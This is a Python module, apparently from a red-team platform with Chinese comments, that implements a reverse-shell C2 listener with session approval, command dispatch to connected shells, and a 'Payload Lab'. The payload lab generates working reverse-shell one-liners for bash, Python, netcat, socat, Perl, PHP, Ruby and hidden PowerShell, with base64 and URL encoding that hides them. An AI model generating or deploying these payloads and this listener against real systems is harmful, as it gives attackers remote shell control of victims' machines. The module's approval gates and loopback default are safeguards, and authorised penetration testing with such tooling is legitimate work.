"""回连监听、交互式会话（C2）与 Payload Lab（渗透/红队并行能力）。

安全边界：
- 监听默认只绑 127.0.0.1；开启监听必须显式 confirm=True（对应 ask 层人工确认语义）；
- 新会话需显式审批（``approve_session``）后才允许 ``send_command`` 下发命令；
- 捕获与命令输出留痕写入 ``c2_sessions`` 表供证据引用；
- 三形态回连地址解析：direct（平台直连）/ ssh（复用 OOB 的 SSH 反向隧道中继）/ manual（已有手工转发）。
"""
from __future__ import annotations
from app.db.gateway import get_sync_connection as _gateway_connect

import base64
import hashlib
import re
import socket
import sqlite3
import threading
import time
import uuid
from datetime import datetime, timedelta, timezone
from typing import Any
from urllib.parse import quote

_LOCK = threading.Lock()
_LISTENERS: dict[str, dict[str, Any]] = {}
_ACTIVE: dict[str, dict[str, Any]] = {}
_MAX_CAPTURE_BYTES = 8192
_PREVIEW_CHARS = 1200
_HOST_RE = re.compile(r"^[A-Za-z0-9.\-:\[\]]{1,255}$")


def _now_iso() -> str:
    return datetime.now(timezone.utc).isoformat()


def _db_path(db_path: str | None = None) -> str:
    if db_path:
        return str(db_path)
    try:
        from app.db import session as _session

        return str(getattr(_session, "DB_PATH", "") or "")
    except Exception:
        return ""


_CREATE_SESSIONS_SQL = """
CREATE TABLE IF NOT EXISTS c2_sessions (
    id TEXT PRIMARY KEY,
    listener_id TEXT NOT NULL DEFAULT '',
    task_id TEXT NOT NULL DEFAULT '',
    bind_addr TEXT NOT NULL DEFAULT '',
    remote_addr TEXT NOT NULL DEFAULT '',
    remote_ip TEXT NOT NULL DEFAULT '',
    remote_port INTEGER NOT NULL DEFAULT 0,
    bytes_received INTEGER NOT NULL DEFAULT 0,
    preview TEXT NOT NULL DEFAULT '',
    proof_sha256 TEXT NOT NULL DEFAULT '',
    status TEXT NOT NULL DEFAULT 'active',
    approved INTEGER NOT NULL DEFAULT 0,
    created_at TEXT NOT NULL DEFAULT '',
    updated_at TEXT NOT NULL DEFAULT ''
)
"""

_EXTRA_COLS = (
    ("status", "TEXT NOT NULL DEFAULT 'active'"),
    ("approved", "INTEGER NOT NULL DEFAULT 0"),
)


def _conn(db_path: str | None = None):
    path = _db_path(db_path)
    if not path:
        return None
    try:
        conn = _gateway_connect(path, timeout=5.0)
        conn.row_factory = sqlite3.Row
        conn.execute(_CREATE_SESSIONS_SQL)
        cols = {str(r[1]) for r in conn.execute("PRAGMA table_info(c2_sessions)").fetchall()}
        for col, decl in _EXTRA_COLS:
            if col not in cols:
                try:
                    conn.execute(f"ALTER TABLE c2_sessions ADD COLUMN {col} {decl}")
                except Exception:
                    pass
        return conn
    except Exception:
        return None


def _create_session_row(
    *, session_id: str, listener_id: str, task_id: str, bind_addr: str, remote_addr: str, db_path: str | None = None
) -> None:
    conn = _conn(db_path)
    if conn is None:
        return
    now = _now_iso()
    remote_ip, _, remote_port = remote_addr.partition(":")
    try:
        conn.execute(
            "INSERT OR REPLACE INTO c2_sessions (id, listener_id, task_id, bind_addr, remote_addr, remote_ip,"
            " remote_port, bytes_received, preview, proof_sha256, status, approved, created_at, updated_at)"
            " VALUES (?, ?, ?, ?, ?, ?, ?, 0, '', '', 'active', 0, ?, ?)",
            (
                session_id, listener_id, task_id, bind_addr, remote_addr,
                remote_ip, int(remote_port or 0) if remote_port.isdigit() else 0, now, now,
            ),
        )
        conn.commit()
    except Exception:
        pass
    finally:
        conn.close()


def _update_session_data(session_id: str, blob: bytes, total_bytes: int, *, db_path: str | None = None,
                         status: str | None = None) -> None:
    conn = _conn(db_path)
    if conn is None:
        return
    try:
        preview = blob[-_PREVIEW_CHARS:].decode("utf-8", errors="replace")
        sha = hashlib.sha256(blob).hexdigest()
        if status:
            conn.execute(
                "UPDATE c2_sessions SET bytes_received = ?, preview = ?, proof_sha256 = ?, status = ?, updated_at = ?"
                " WHERE id = ?",
                (total_bytes, preview, sha, status, _now_iso(), session_id),
            )
        else:
            conn.execute(
                "UPDATE c2_sessions SET bytes_received = ?, preview = ?, proof_sha256 = ?, updated_at = ? WHERE id = ?",
                (total_bytes, preview, sha, _now_iso(), session_id),
            )
        conn.commit()
    except Exception:
        pass
    finally:
        conn.close()


def _set_session_status(session_id: str, status: str, db_path: str | None = None) -> None:
    conn = _conn(db_path)
    if conn is None:
        return
    try:
        conn.execute("UPDATE c2_sessions SET status = ?, updated_at = ? WHERE id = ?", (status, _now_iso(), session_id))
        conn.commit()
    except Exception:
        pass
    finally:
        conn.close()


def list_sessions(*, listener_id: str = "", task_id: str = "", limit: int = 30, db_path: str | None = None) -> list[dict[str, Any]]:
    conn = _conn(db_path)
    if conn is None:
        return []
    try:
        clauses: list[str] = []
        params: list[Any] = []
        if listener_id:
            clauses.append("listener_id = ?")
            params.append(listener_id)
        if task_id:
            clauses.append("task_id = ?")
            params.append(task_id)
        where = (" WHERE " + " AND ".join(clauses)) if clauses else ""
        rows = conn.execute(
            f"SELECT * FROM c2_sessions{where} ORDER BY created_at DESC LIMIT ?",
            [*params, max(1, min(int(limit or 30), 200))],
        ).fetchall()
        return [dict(r) for r in rows]
    except Exception:
        return []
    finally:
        conn.close()


def approve_session(session_id: str, approved: bool = True, *, db_path: str | None = None) -> dict[str, Any]:
    """植入体/回连会话人工审批：通过后才允许对该会话下发命令。"""
    conn = _conn(db_path)
    if conn is None:
        return {"ok": False, "error": "数据库不可用"}
    try:
        row = conn.execute("SELECT id FROM c2_sessions WHERE id = ?", (session_id,)).fetchone()
        if row is None:
            return {"ok": False, "error": "会话不存在"}
        conn.execute(
            "UPDATE c2_sessions SET approved = ?, updated_at = ? WHERE id = ?",
            (1 if approved else 0, _now_iso(), session_id),
        )
        conn.commit()
        return {"ok": True, "session_id": session_id, "approved": bool(approved)}
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "error": str(exc)[:200]}
    finally:
        conn.close()


def send_command(session_id: str, command: str, *, wait: float = 1.5, db_path: str | None = None) -> dict[str, Any]:
    """向已审批且在线的回连会话下发命令并回读输出（需先 approve_session）。"""
    cmd = str(command or "").strip()
    if not cmd:
        return {"ok": False, "error": "command 不能为空"}
    conn = _conn(db_path)
    row = None
    if conn is not None:
        try:
            row = conn.execute("SELECT * FROM c2_sessions WHERE id = ?", (session_id,)).fetchone()
        finally:
            conn.close()
    if row is None:
        return {"ok": False, "error": "会话不存在"}
    if not int(row["approved"] or 0):
        return {
            "ok": False,
            "approval_required": True,
            "error": "回连会话未审批：请先调用 /api/p4/c2/sessions/{id}/approve 确认后再下发命令",
        }
    with _LOCK:
        active = _ACTIVE.get(session_id)
    if active is None or not active.get("alive"):
        return {"ok": False, "error": "会话不在线（连接已关闭或监听进程已重启）"}
    sock: socket.socket = active["sock"]
    try:
        sock.sendall((cmd + "\n").encode("utf-8", "replace"))
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "error": f"命令发送失败: {exc}"}
    deadline = time.time() + max(0.2, min(float(wait or 1.5), 10.0))
    start_len = len(active["buffer"])
    while time.time() < deadline:
        with _LOCK:
            if len(active["buffer"]) > start_len:
                break
        time.sleep(0.05)
    # 等到有数据后再给一个短暂静默窗，尽量收全当次命令输出
    quiet_until = min(deadline, time.time() + 0.35)
    while time.time() < quiet_until:
        with _LOCK:
            cur = len(active["buffer"])
        time.sleep(0.1)
        with _LOCK:
            if len(active["buffer"]) == cur:
                break
    with _LOCK:
        blob = bytes(active["buffer"])
    new_bytes = blob[start_len:]
    output = new_bytes[:4000].decode("utf-8", errors="replace")
    if new_bytes:
        _update_session_data(session_id, blob, len(blob), db_path=db_path)
    return {"ok": True, "session_id": session_id, "command": cmd, "output": output, "bytes": len(new_bytes)}


def _resolve_endpoint(mode: str, bind_host: str, port: int, manual_endpoint: str, advertise_host: str) -> tuple[str, str]:
    """返回 (callback_endpoint, error)。"""
    if mode == "direct":
        host = advertise_host or (bind_host if bind_host not in ("0.0.0.0", "::") else "127.0.0.1")
        return f"{host}:{port}", ""
    if mode == "ssh":
        try:
            from app.tools.oob_verifier import get_oob_relay_settings

            cfg = get_oob_relay_settings()
            ssh_host = str(cfg.get("ssh_host") or "").strip()
            if not ssh_host:
                return "", "SSH 中继未配置：请先在回连设置中填写 ssh_host / remote_bind_port"
            remote_port = int(cfg.get("remote_bind_port") or port)
            return f"{ssh_host}:{remote_port}", ""
        except Exception as exc:  # noqa: BLE001
            return "", f"读取 SSH 中继配置失败: {exc}"
    if mode == "manual":
        ep = str(manual_endpoint or "").strip()
        if not ep:
            return "", "manual 模式必须提供 manual_endpoint（如 203.0.113.5:4444）"
        return ep, ""
    return "", f"不支持的 mode: {mode}（可选 direct / ssh / manual）"


def _parse_expires(rec: dict[str, Any]) -> datetime | None:
    raw = str(rec.get("expires_at") or "").strip()
    if not raw:
        return None
    try:
        dt = datetime.fromisoformat(raw.replace("Z", "+00:00"))
    except ValueError:
        return None
    if dt.tzinfo is None:
        dt = dt.replace(tzinfo=timezone.utc)
    return dt


def _lease_expired(rec: dict[str, Any], now: datetime | None = None) -> bool:
    exp = _parse_expires(rec)
    if exp is None:
        return False
    return exp <= (now or datetime.now(timezone.utc))


def _is_loopback_host(bind_host: str) -> bool:
    h = str(bind_host or "").strip().lower().strip("[]")
    return h in ("127.0.0.1", "localhost", "::1", "0:0:0:0:0:0:0:1")


def firewall_lease_plan(bind_host: str, port: int, ttl_seconds: int = 0) -> dict[str, Any]:
    """生成宿主防火墙临时放行端口的只读计划（绝不执行命令，供人工或特权助手审批执行）。"""
    try:
        ttl = max(0, min(int(ttl_seconds or 0), 86400))
        p = int(port)
    except (TypeError, ValueError):
        ttl, p = 0, 0
    return {
        "executed": False,
        "bind_host": str(bind_host or ""),
        "port": p,
        "ttl_seconds": ttl,
        "open_commands": [
            f"sudo iptables -I INPUT -p tcp --dport {p} -j ACCEPT",
            f"sudo nft add rule inet filter input tcp dport {p} accept",
        ],
        "cleanup_commands": [
            f"sudo iptables -D INPUT -p tcp --dport {p} -j ACCEPT",
            f"sudo nft delete rule inet filter input tcp dport {p} accept",
        ],
        "note": "以上仅为只读计划，平台不会自动执行；临时放行后须在租约到期前手动移除规则并核对监听状态",
    }


def sweep_expired_listeners(now: datetime | None = None) -> dict[str, Any]:
    """停止所有已超过租约到期时间的活跃监听器。"""
    cur = now or datetime.now(timezone.utc)
    with _LOCK:
        expired = [
            lid for lid, rec in _LISTENERS.items()
            if rec.get("active") and _lease_expired(rec, cur)
        ]
    stopped: list[str] = []
    for lid in expired:
        res = stop_listener(lid)
        if res.get("ok"):
            stopped.append(lid)
    return {"stopped": len(stopped), "listener_ids": stopped}


def _serve(listener_id: str, rec: dict[str, Any]) -> None:
    sock: socket.socket = rec["sock"]
    while rec.get("active"):
        try:
            client, addr = sock.accept()
        except socket.timeout:
            if _lease_expired(rec):
                break
            continue
        except OSError:
            break
        remote_addr = f"{addr[0]}:{addr[1]}" if isinstance(addr, tuple) else str(addr)
        session_id = uuid.uuid4().hex[:16]
        _create_session_row(
            session_id=session_id, listener_id=listener_id, task_id=rec.get("task_id", ""),
            bind_addr=rec.get("bind", ""), remote_addr=remote_addr, db_path=rec.get("db_path"),
        )
        conn_rec: dict[str, Any] = {
            "sock": client, "listener_id": listener_id, "task_id": rec.get("task_id", ""),
            "buffer": bytearray(), "alive": True, "db_path": rec.get("db_path"),
        }
        with _LOCK:
            _ACTIVE[session_id] = conn_rec
            rec["sessions"] = int(rec.get("sessions", 0)) + 1
            rec["last_session_id"] = session_id
        threading.Thread(
            target=_session_reader, args=(session_id, conn_rec), daemon=True, name=f"riddle-c2s-{session_id}",
        ).start()
    if rec.get("active") and _lease_expired(rec):
        stop_listener(listener_id)


def _session_reader(session_id: str, conn_rec: dict[str, Any]) -> None:
    sock: socket.socket = conn_rec["sock"]
    sock.settimeout(0.8)
    db_path = conn_rec.get("db_path")
    try:
        while conn_rec.get("alive"):
            try:
                data = sock.recv(4096)
            except socket.timeout:
                continue
            except OSError:
                break
            if not data:
                break
            with _LOCK:
                buf: bytearray = conn_rec["buffer"]
                if len(buf) < _MAX_CAPTURE_BYTES:
                    buf.extend(data[: _MAX_CAPTURE_BYTES - len(buf)])
                blob = bytes(buf)
            _update_session_data(session_id, blob, len(blob), db_path=db_path)
    finally:
        conn_rec["alive"] = False
        try:
            sock.close()
        except Exception:
            pass
        with _LOCK:
            _ACTIVE.pop(session_id, None)
        _set_session_status(session_id, "closed", db_path=db_path)


def start_listener(
    *,
    task_id: str = "",
    mode: str = "direct",
    port: int = 0,
    bind_host: str = "127.0.0.1",
    manual_endpoint: str = "",
    advertise_host: str = "",
    confirm: bool = False,
    ttl_seconds: int = 0,
    db_path: str | None = None,
) -> dict[str, Any]:
    """启动回连监听（需 confirm=True 人工确认）；可设 ttl_seconds 租约到期自动停止。"""
    mode = str(mode or "direct").strip().lower()
    if mode not in ("direct", "ssh", "manual"):
        return {"ok": False, "error": f"不支持的 mode: {mode}（可选 direct / ssh / manual）"}
    if not confirm:
        return {
            "ok": False,
            "approval_required": True,
            "error": "开启回连监听属于平台能力边界变更，必须显式 confirm=true 确认后执行",
        }
    try:
        ttl = int(ttl_seconds or 0)
    except (TypeError, ValueError):
        return {"ok": False, "error": "ttl_seconds 必须为整数"}
    if ttl < 0:
        return {"ok": False, "error": "ttl_seconds 不能为负数"}
    ttl = min(ttl, 86400)
    bind = str(bind_host or "127.0.0.1").strip() or "127.0.0.1"
    try:
        want_port = int(port or 0)
    except (TypeError, ValueError):
        return {"ok": False, "error": "port 必须为整数"}
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((bind, want_port))
        sock.listen(8)
        if ttl > 0:
            sock.settimeout(1.0)
        bound_port = int(sock.getsockname()[1])
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "error": f"监听端口绑定失败: {exc}"}

    endpoint, err = _resolve_endpoint(mode, bind, bound_port, manual_endpoint, advertise_host)
    if err:
        try:
            sock.close()
        except Exception:
            pass
        return {"ok": False, "error": err}

    listener_id = uuid.uuid4().hex[:12]
    now_dt = datetime.now(timezone.utc)
    expires_at = (now_dt + timedelta(seconds=ttl)).isoformat() if ttl > 0 else ""
    rec: dict[str, Any] = {
        "id": listener_id,
        "sock": sock,
        "task_id": str(task_id or ""),
        "mode": mode,
        "bind_host": bind,
        "port": bound_port,
        "bind": f"{bind}:{bound_port}",
        "callback_endpoint": endpoint,
        "created_at": _now_iso(),
        "lease_seconds": ttl,
        "expires_at": expires_at,
        "sessions": 0,
        "active": True,
        "db_path": db_path,
    }
    thread = threading.Thread(target=_serve, args=(listener_id, rec), daemon=True, name=f"riddle-c2-{listener_id}")
    rec["thread"] = thread
    with _LOCK:
        _LISTENERS[listener_id] = rec
    thread.start()
    out: dict[str, Any] = {
        "ok": True,
        "listener_id": listener_id,
        "mode": mode,
        "bind": rec["bind"],
        "callback_endpoint": endpoint,
        "lease_seconds": ttl,
        "expires_at": expires_at,
        "guidance": (
            f"在目标上执行指向 {endpoint} 的回连命令（可用 payload_lab 生成载荷），"
            f"收到会话后用 GET /api/p4/c2/sessions?listener_id={listener_id} 查看并审批，"
            "再调用 /api/p4/c2/sessions/{id}/command 下发命令。"
        ),
    }
    if not _is_loopback_host(bind):
        out["firewall_plan"] = firewall_lease_plan(bind, bound_port, ttl)
    return out


def stop_listener(listener_id: str) -> dict[str, Any]:
    with _LOCK:
        rec = _LISTENERS.get(listener_id)
        active_ids = [sid for sid, c in _ACTIVE.items() if c.get("listener_id") == listener_id]
    if rec is None:
        return {"ok": False, "error": "监听不存在或已停止"}
    rec["active"] = False
    try:
        rec["sock"].close()
    except Exception:
        pass
    for sid in active_ids:
        with _LOCK:
            c = _ACTIVE.get(sid)
        if c:
            c["alive"] = False
            try:
                c["sock"].close()
            except Exception:
                pass
    return {"ok": True, "listener_id": listener_id, "sessions": int(rec.get("sessions", 0))}


def listener_status() -> list[dict[str, Any]]:
    sweep_expired_listeners()
    now_dt = datetime.now(timezone.utc)
    with _LOCK:
        rows = list(_LISTENERS.values())
    out: list[dict[str, Any]] = []
    for r in rows:
        exp = _parse_expires(r)
        remaining = 0
        if r.get("active") and exp is not None:
            remaining = max(0, int((exp - now_dt).total_seconds()))
        out.append({
            "listener_id": r["id"], "task_id": r.get("task_id", ""), "mode": r.get("mode", ""),
            "bind": r.get("bind", ""), "callback_endpoint": r.get("callback_endpoint", ""),
            "active": bool(r.get("active")), "sessions": int(r.get("sessions", 0)),
            "last_session_id": r.get("last_session_id", ""), "created_at": r.get("created_at", ""),
            "lease_seconds": int(r.get("lease_seconds", 0) or 0),
            "expires_at": r.get("expires_at", ""), "remaining_seconds": remaining,
        })
    return out


def _payload_templates(host: str, port: int) -> dict[str, str]:
    return {
        "bash": f"bash -i >& /dev/tcp/{host}/{port} 0>&1",
        "bash_196": f"0<&196;exec 196<>/dev/tcp/{host}/{port}; sh <&196 >&196 2>&196",
        "python3": (
            "python3 -c 'import socket,subprocess,os;s=socket.socket();"
            f's.connect(("{host}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);'
            'os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])\''
        ),
        "nc": f"rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {host} {port} >/tmp/f",
        "socat": f"socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{host}:{port}",
        "perl": (
            "perl -e 'use Socket;$i=\"" + host + "\";$p=" + str(port) + ";"
            "socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
            "if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");"
            "open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'"
        ),
        "php": (
            "php -r '$sock=fsockopen(\"" + host + "\"," + str(port) + ");"
            "exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
        ),
        "ruby": f"ruby -rsocket -e'f=TCPSocket.open(\"{host}\",{port}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
        "powershell": (
            "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \""
            f"$c=New-Object System.Net.Sockets.TCPClient('{host}',{port});$s=$c.GetStream();"
            "[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){"
            "$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);"
            "$sb=(iex $d 2>&1|Out-String);$sB=[text.encoding]::ASCII.GetBytes($sb);"
            "$s.Write($sB,0,$sB.Length);$s.Flush()};$c.Close()\""
        ),
    }


def generate_payload(kind: str, host: str, port: int, encode: str = "raw") -> dict[str, Any]:
    """生成回连载荷（仅用于授权目标验证）；encode: raw / base64 / url。"""
    k = str(kind or "bash").strip().lower()
    host = str(host or "").strip()
    try:
        p = int(port or 0)
    except (TypeError, ValueError):
        return {"ok": False, "error": "port 必须为整数"}
    if not host or not (1 <= p <= 65535):
        return {"ok": False, "error": "host 必填且 port 必须在 1-65535"}
    if not _HOST_RE.match(host) or "--" in host:
        return {"ok": False, "error": "host 含非法字符（仅允许主机名/IP 字符集），已拒绝生成以防模板注入"}
    templates = _payload_templates(host, p)
    if k not in templates:
        return {"ok": False, "error": f"不支持的 kind: {kind}（可选：{sorted(templates.keys())}）"}
    raw = templates[k]
    enc = str(encode or "raw").strip().lower()
    if enc == "raw":
        payload = raw
    elif enc == "base64":
        if k == "powershell":
            b64 = base64.b64encode(raw.encode("utf-16le")).decode("ascii")
            payload = f"powershell -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand {b64}"
        else:
            b64 = base64.b64encode(raw.encode("utf-8")).decode("ascii")
            payload = f"echo {b64} | base64 -d | bash"
    elif enc == "url":
        payload = quote(raw, safe="")
    else:
        return {"ok": False, "error": f"不支持的 encode: {encode}（可选 raw / base64 / url）"}
    static_check: dict[str, Any] = {"ok": True, "checks": [], "warnings": []}
    try:
        from app.tools.c2_protocol import validate_payload_static

        static_check = validate_payload_static(k, raw, host, p)
    except Exception:
        pass
    return {
        "ok": True, "kind": k, "host": host, "port": p, "encode": enc,
        "payload": payload, "raw": raw,
        "checks": ["host 字符集白名单通过", "port 范围合法", "固定模板 + 参数转义，无用户输入拼接注入"],
        "static_check": static_check,
    }
